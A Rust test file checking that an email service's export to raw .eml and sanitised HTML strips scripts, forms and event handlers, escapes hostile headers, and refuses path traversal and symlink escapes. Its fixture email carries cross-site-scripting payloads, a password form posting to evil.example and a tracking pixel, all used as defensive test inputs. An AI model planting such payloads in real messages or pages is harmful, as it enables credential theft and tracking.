//! Reference test/printable-export.test.mjs, the service parts (export_email raw and HTML; PDF needs a browser and is
//! only checked where it is refused before printing): the source comes from a fake Bridge, files go to temporary
//! directories.
#![allow(clippy::unwrap_used)]

mod attach_common;
mod imap_common;

#[cfg(unix)]
use std::path::Path;

use attach_common::*;
use base64::Engine;
use pmb_core::helpers::create_email_id;
use pmb_core::thread_print::{ThreadCandidate, ThreadCopy};
use pmb_core::types::ProtonRuntimeConfig;
use pmb_mail::SimpleImapService;
use pmb_mail::simple_imap::{PrintFormat, ThreadLookup};
#[cfg(unix)]
use pmb_mail::simple_imap::{SaveAttachmentsInput, attachment_dir_name};
use pmb_mail::testing::fake_bridge::{FakeBridge, FakeFolder};

const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

fn hostile_source() -> Vec<u8> {
    let html = r#"<html><head><title>head title</title><base href="https://evil.example/"></head>
<body onload="steal()"><script>alert("pwn")</script><p onclick="steal()">Zażółć gęślą jaźń</p>
<form action="https://evil.example/f"><input name="password"></form><img src="https://evil.example/pixel.gif">
<a href="https://example.com/ok">ok link</a><img src="cid:logo@x" alt="logo"></body></html>"#;
    let subject = base64::engine::general_purpose::STANDARD
        .encode("</title><script>alert(2)</script> Zażółć");
    [
        "From: \"<img src=x onerror=alert(1)>\" <alice@example.com>".to_owned(),
        "To: owner@example.com".into(),
        "Date: Tue, 3 Mar 2026 10:15:00 +0000".into(),
        format!("Subject: =?utf-8?B?{subject}?="),
        "Message-ID: <hostile@example.com>".into(),
        "MIME-Version: 1.0".into(),
        "Content-Type: multipart/mixed; boundary=\"mix\"".into(),
        String::new(),
        "--mix".into(),
        "Content-Type: text/html; charset=utf-8".into(),
        String::new(),
        html.into(),
        "--mix".into(),
        "Content-Type: image/png".into(),
        "Content-Transfer-Encoding: base64".into(),
        "Content-ID: <logo@x>".into(),
        "Content-Disposition: inline; filename=\"logo.png\"".into(),
        String::new(),
        PNG.into(),
        "--mix--".into(),
        String::new(),
    ]
    .join("\r\n")
    .into_bytes()
}

fn plain_source(subject: &str, body: &str, extra: &[&str]) -> Vec<u8> {
    let mut lines = vec![
        "From: bob@example.com".to_owned(),
        "To: owner@example.com".into(),
        format!("Subject: {subject}"),
    ];
    lines.extend(extra.iter().map(|l| (*l).to_owned()));
    lines.extend([
        "Content-Type: text/plain; charset=utf-8".into(),
        String::new(),
        body.into(),
    ]);
    lines.join("\r\n").into_bytes()
}

/// A download directory under a temporary root; INBOX holds `sources` as uids 1, 2, ...
async fn setup(
    sources: Vec<Vec<u8>>,
    runtime: impl FnOnce(&Dirs) -> ProtonRuntimeConfig,
) -> (Dirs, FakeBridge, SimpleImapService) {
    let dirs = Dirs::new();
    let messages = sources
        .iter()
        .enumerate()
        .map(|(i, src)| fake(i as u32 + 1, src))
        .collect();
    let bridge = bridge_with_messages("INBOX", messages).await;
    let runtime = runtime(&dirs);
    let service = SimpleImapService::new(imap_common::config_for(
        bridge.port,
        runtime,
        &s(&dirs.data()),
    ));
    (dirs, bridge, service)
}

fn read_only(dirs: &Dirs) -> ProtonRuntimeConfig {
    ProtonRuntimeConfig {
        read_only: true,
        allow_send: false,
        ..runtime_with(Some(&dirs.downloads()))
    }
}

fn fetched(bridge: &FakeBridge) -> bool {
    bridge.commands().iter().any(|c| c.contains("FETCH"))
}

#[tokio::test]
async fn export_email_format_html_writes_an_owner_only_page_into_the_download_directory_also_in_read_only_mode()
 {
    let (dirs, _bridge, service) = setup(vec![hostile_source()], read_only).await;
    let result = service
        .export_printable(&inbox_id(1), PrintFormat::Html, None, None)
        .await
        .unwrap();
    assert_eq!(result.format, PrintFormat::Html);
    assert_eq!(result.message_count, 1);
    assert!(
        result.output_path.starts_with(&s(&dirs.downloads()))
            && result.output_path.ends_with(".html"),
        "{}",
        result.output_path
    );
    let page = read(&result.output_path);
    assert!(page.contains("Zażółć gęślą jaźń"));
    for banned in [
        "<script",
        "<form",
        "<input",
        "<base",
        "evil.example",
        "onload",
        "onclick",
        "head title",
    ] {
        assert!(!page.contains(banned), "{banned}");
    }
    assert!(page.contains("&lt;img src=x onerror=alert(1)&gt;"));
    assert!(
        page.contains(&format!("src=\"data:image/png;base64,{PNG}\"")),
        "the cid image is embedded"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            std::fs::metadata(&result.output_path)
                .unwrap()
                .permissions()
                .mode()
                & 0o777,
            0o600
        );
    }
}

#[tokio::test]
async fn export_email_without_format_still_writes_the_raw_source_byte_for_byte() {
    let (_dirs, _bridge, service) = setup(vec![hostile_source()], read_only).await;
    let result = service.export_email(&inbox_id(1), None).await.unwrap();
    let json = serde_json::to_value(&result).unwrap();
    let mut keys: Vec<&String> = json.as_object().unwrap().keys().collect();
    keys.sort();
    assert_eq!(keys, ["emailId", "outputPath"]);
    assert!(result.output_path.ends_with(".eml"));
    assert_eq!(
        std::fs::read(&result.output_path).unwrap(),
        hostile_source()
    );
}

#[tokio::test]
async fn export_email_refuses_a_bad_format_thread_with_eml_and_a_destination_outside_the_download_directory_before_fetching()
 {
    let (dirs, bridge, service) = setup(vec![hostile_source()], read_only).await;
    let outside = s(&dirs.root().join("outside.out"));
    for format in [PrintFormat::Html, PrintFormat::Pdf] {
        for target in [outside.as_str(), "../outside.out"] {
            let error = service
                .export_printable(&inbox_id(1), format, Some(target), None)
                .await
                .unwrap_err();
            assert!(
                error.message.contains("escapes the allowed directory"),
                "{format:?} {target}: {}",
                error.message
            );
        }
    }
    for target in [outside.as_str(), "../outside.out"] {
        let error = service
            .export_email(&inbox_id(1), Some(target))
            .await
            .unwrap_err();
        assert!(
            error.message.contains("escapes the allowed directory"),
            "eml {target}: {}",
            error.message
        );
    }
    assert!(!fetched(&bridge), "{:?}", bridge.commands());
    assert!(!dirs.root().join("outside.out").exists());
}

fn view(email_id: &str, folder: &str, is_virtual: bool) -> ThreadCandidate {
    ThreadCandidate {
        message_id: None,
        copies: vec![ThreadCopy {
            email_id: email_id.into(),
            folder: folder.into(),
            excluded: None,
            is_virtual,
        }],
    }
}

/// The conversation as the tool hands it over (it reads it from the index).
fn lookup(candidates: Vec<ThreadCandidate>) -> Option<ThreadLookup> {
    Some(Box::new(move |_| Box::pin(async move { Ok(candidates) })))
}

/// Bodies printed on the page, tags removed, in order.
fn bodies(page: &str) -> Vec<String> {
    let pattern =
        regex::Regex::new(r#"(?s)<div class="mail-body">\n(.*?)\n</div>\n(?:<section|</article>)"#)
            .unwrap();
    let tags = regex::Regex::new(r"<[^>]+>").unwrap();
    pattern
        .captures_iter(page)
        .map(|c| tags.replace_all(&c[1], "").trim().to_owned())
        .collect()
}

/// The service half: the conversation the caller names (the tool reads it from the index) is printed oldest first.
#[tokio::test]
async fn export_email_thread_true_puts_the_whole_conversation_in_date_order_for_the_account_the_id_names()
 {
    let sources = (1..=3)
        .map(|uid| {
            let id = format!("Message-ID: <m{uid}@example.com>");
            let date = format!("Date: Thu, {uid:02} Jan 2026 12:00:00 +0000");
            plain_source("Plan", &format!("body number {uid}"), &[&id, &date])
        })
        .collect();
    let (_dirs, _bridge, service) = setup(sources, read_only).await;
    let candidates = (1..=3)
        .map(|uid| view(&inbox_id(uid), "INBOX", false))
        .collect();
    let result = service
        .export_printable(&inbox_id(2), PrintFormat::Html, None, lookup(candidates))
        .await
        .unwrap();
    assert_eq!(result.message_count, 3);
    assert_eq!(result.email_id, inbox_id(2));
    assert!(
        result.output_path.ends_with("_thread.html"),
        "{}",
        result.output_path
    );
    let page = read(&result.output_path);
    let order: Vec<String> = regex::Regex::new(r"body number (\d)")
        .unwrap()
        .captures_iter(&page)
        .map(|c| c[1].to_owned())
        .collect();
    assert_eq!(order, ["1", "2", "3"]);
}

/// The folders whose mailbox was open when each SEARCH ran.
fn searched_folders(bridge: &FakeBridge) -> Vec<String> {
    let mut open = String::new();
    let mut out = Vec::new();
    for command in bridge.commands() {
        let upper = command.to_uppercase();
        if let Some(rest) = upper
            .strip_prefix("EXAMINE ")
            .or_else(|| upper.strip_prefix("SELECT "))
        {
            let _ = rest;
            open = command
                .split_once(' ')
                .unwrap()
                .1
                .trim_matches('"')
                .to_owned();
        } else if upper.starts_with("UID SEARCH") || upper.starts_with("SEARCH") {
            out.push(open.clone());
        }
    }
    out
}

#[tokio::test]
async fn a_message_seen_only_through_all_mail_or_a_label_is_looked_up_in_the_real_folders_and_marked_when_none_has_it()
 {
    let root = "<root@example.com>";
    let source = |day: u32, body: &str| {
        let id = format!("Message-ID: <v{day}@example.com>");
        let date = format!("Date: Thu, {day:02} Jan 2026 12:00:00 +0000");
        let reply = format!("In-Reply-To: {root}");
        let refs = format!("References: {root}");
        plain_source("Plan", body, &[&id, &date, &reply, &refs])
    };
    let views = [
        (101, 1, "requested, really trashed"),
        (102, 2, "spam seen in All Mail"),
        (103, 3, "archived"),
        (104, 4, "found nowhere"),
    ];
    let all_mail: Vec<_> = views
        .iter()
        .map(|(uid, day, body)| fake(*uid, &source(*day, body)))
        .collect();
    // What the server really holds. Day 4 has only a differing copy in Trash.
    let folder = |special: Option<&str>, messages: Vec<_>| {
        let f = FakeFolder::new(VALIDITY, messages);
        match special {
            Some(flag) => f.special(flag),
            None => f,
        }
    };
    let bridge = imap_common::bridge_with(vec![
        ("INBOX".into(), folder(Some("\\Inbox"), Vec::new())),
        (
            "Archive".into(),
            folder(Some("\\Archive"), vec![fake(3, &source(3, "archived"))]),
        ),
        ("All Mail".into(), folder(Some("\\All"), all_mail)),
        (
            "Labels/Work".into(),
            folder(None, vec![fake(105, &source(5, "a draft with a label"))]),
        ),
        (
            "Drafts".into(),
            folder(
                Some("\\Drafts"),
                vec![fake(5, &source(5, "a draft with a label"))],
            ),
        ),
        (
            "Spam".into(),
            folder(
                Some("\\Junk"),
                vec![fake(2, &source(2, "spam seen in All Mail"))],
            ),
        ),
        (
            "Trash".into(),
            folder(
                Some("\\Trash"),
                vec![
                    fake(1, &source(1, "requested, really trashed")),
                    fake(4, &source(4, "something else")),
                ],
            ),
        ),
    ])
    .await;
    let dirs = Dirs::new();
    let service = SimpleImapService::new(imap_common::config_for(
        bridge.port,
        read_only(&dirs),
        &s(&dirs.data()),
    ));
    let id = |folder: &str, uid: u32| create_email_id(folder, uid, Some(&VALIDITY.to_string()));
    let mut candidates: Vec<ThreadCandidate> = views
        .iter()
        .map(|(uid, _, _)| view(&id("All Mail", *uid), "All Mail", true))
        .collect();
    candidates.push(view(&id("Labels/Work", 105), "Labels/Work", true));
    for (candidate, day) in candidates.iter_mut().zip(1..) {
        candidate.message_id = Some(format!("<v{day}@example.com>"));
    }
    bridge.fail_next("EXAMINE \"INBOX\"", "NO connection lost");

    let result = service
        .export_printable(
            &id("All Mail", 101),
            PrintFormat::Html,
            None,
            lookup(candidates),
        )
        .await
        .unwrap();
    let page = read(&result.output_path);
    assert_eq!(
        bodies(&page),
        ["requested, really trashed", "archived", "found nowhere"]
    );
    let folders: Vec<String> = regex::Regex::new(r"<th>Folder</th><td>([^<]*)</td>")
        .unwrap()
        .captures_iter(&page)
        .map(|c| c[1].to_owned())
        .collect();
    assert_eq!(
        folders,
        ["Trash, All Mail", "Archive, All Mail", "All Mail"]
    );
    assert_eq!(
        page.matches("<th>Note</th><td>Folder not verified:")
            .count(),
        1
    );
    let notes = result.notes.unwrap();
    let [left_out, unverified] = notes.as_slice() else {
        panic!("{notes:?}")
    };
    assert!(
        left_out.ends_with("leaves these folders out: 1 in Drafts, 1 in Spam.")
            || left_out.ends_with("leaves these folders out: 1 in Spam, 1 in Drafts."),
        "{left_out}"
    );
    assert!(
        !left_out.contains("Trash"),
        "the requested message is printed, so it is not counted"
    );
    assert!(
        unverified.starts_with("Folder not verified for 1 message(s)"),
        "{unverified}"
    );
    assert!(page.find("Folder not verified for 1").unwrap() < page.find("<article").unwrap());
    let searched = searched_folders(&bridge);
    assert!(
        !searched
            .iter()
            .any(|f| f == "All Mail" || f.starts_with("Labels/")),
        "views are not searched: {searched:?}"
    );
    let mut first: Vec<String> = searched.iter().take(3).cloned().collect();
    first.sort();
    assert_eq!(
        first,
        ["Drafts", "Spam", "Trash"],
        "excluded folders are searched first: {searched:?}"
    );
}

#[cfg(unix)]
fn pdf_runtime(dirs: &Dirs) -> ProtonRuntimeConfig {
    ProtonRuntimeConfig {
        pdf_browser: Some("/bin/sh".into()),
        ..read_only(dirs)
    }
}

#[cfg(unix)]
#[tokio::test]
async fn a_symbolic_link_planted_as_the_messages_default_folder_cannot_take_a_file_outside_the_download_directory()
 {
    let source = mime(
        "Files",
        "<files@example.com>",
        &[part("report.pdf", "application/pdf", "bytes")],
    );
    let (dirs, _bridge, service) = setup(vec![source], pdf_runtime).await;
    let id = inbox_id(1);
    let outside = dirs.root().join("outside");
    let folder = dirs.downloads().join(attachment_dir_name(&id));
    std::fs::create_dir_all(dirs.downloads()).unwrap();
    std::fs::create_dir(&outside).unwrap();
    let expect = |error: pmb_mail::MailError, what: &str| {
        assert!(
            error.message.contains("default save folder leads outside"),
            "{what}: {}",
            error.message
        );
    };
    for target in [outside.clone(), dirs.root().join("nowhere")] {
        let _ = std::fs::remove_file(&folder);
        std::os::unix::fs::symlink(&target, &folder).unwrap();
        expect(service.export_email(&id, None).await.unwrap_err(), "eml");
        for format in [PrintFormat::Html, PrintFormat::Pdf] {
            expect(
                service
                    .export_printable(&id, format, None, None)
                    .await
                    .unwrap_err(),
                "printable",
            );
        }
        expect(
            service
                .save_attachment(&id, "report.pdf", None)
                .await
                .unwrap_err(),
            "save_attachment",
        );
        let all = SaveAttachmentsInput {
            email_id: id.clone(),
            ..SaveAttachmentsInput::default()
        };
        expect(
            service.save_attachments(&all).await.unwrap_err(),
            "save_attachments",
        );
    }
    assert!(names(&outside).is_empty());
    assert!(!dirs.root().join("nowhere").exists());
    std::fs::remove_file(&folder).unwrap();
    service
        .save_attachment(&id, "report.pdf", None)
        .await
        .unwrap();
    service
        .save_attachment(&id, "report.pdf", None)
        .await
        .unwrap();
    assert_eq!(names(&folder).len(), 2, "a real folder still takes saves");
}

#[cfg(unix)]
#[tokio::test]
async fn without_a_download_directory_the_default_folder_in_the_data_directory_is_guarded_the_same_way()
 {
    let source = mime(
        "Files",
        "<files@example.com>",
        &[part("report.pdf", "application/pdf", "bytes")],
    );
    let (dirs, _bridge, service) =
        setup(vec![source.clone(), source], |_| imap_common::runtime()).await;
    service
        .save_attachment(&inbox_id(1), "report.pdf", None)
        .await
        .unwrap();
    service
        .save_attachment(&inbox_id(1), "report.pdf", None)
        .await
        .unwrap();
    let attachments = dirs.data().join("attachments");
    let outside = dirs.root().join("outside");
    std::fs::create_dir(&outside).unwrap();
    std::os::unix::fs::symlink(
        &outside,
        attachments.join(attachment_dir_name(&inbox_id(2))),
    )
    .unwrap();
    let error = service
        .save_attachment(&inbox_id(2), "report.pdf", None)
        .await
        .unwrap_err();
    assert!(
        error.message.contains("default save folder leads outside"),
        "{}",
        error.message
    );
    assert!(names(&outside).is_empty());
}

#[cfg(unix)]
#[tokio::test]
async fn export_email_never_writes_through_a_symbolic_link_planted_at_the_destination() {
    let (dirs, _bridge, service) = setup(vec![plain_source("x", "secret", &[])], read_only).await;
    std::fs::create_dir_all(dirs.downloads()).unwrap();
    for format in ["eml", "html"] {
        let outside = dirs.root().join(format!("outside.{format}"));
        let target = dirs.downloads().join(format!("planted.{format}"));
        std::os::unix::fs::symlink(&outside, &target).unwrap();
        let destination = s(&target);
        if format == "eml" {
            service
                .export_email(&inbox_id(1), Some(&destination))
                .await
                .unwrap();
        } else {
            service
                .export_printable(&inbox_id(1), PrintFormat::Html, Some(&destination), None)
                .await
                .unwrap();
        }
        assert!(!outside.exists(), "{format}: nothing was written outside");
        assert!(
            std::fs::symlink_metadata(&target).unwrap().is_file(),
            "{format}: the link was replaced by the file"
        );
        assert!(Path::new(&target).exists());
    }
}
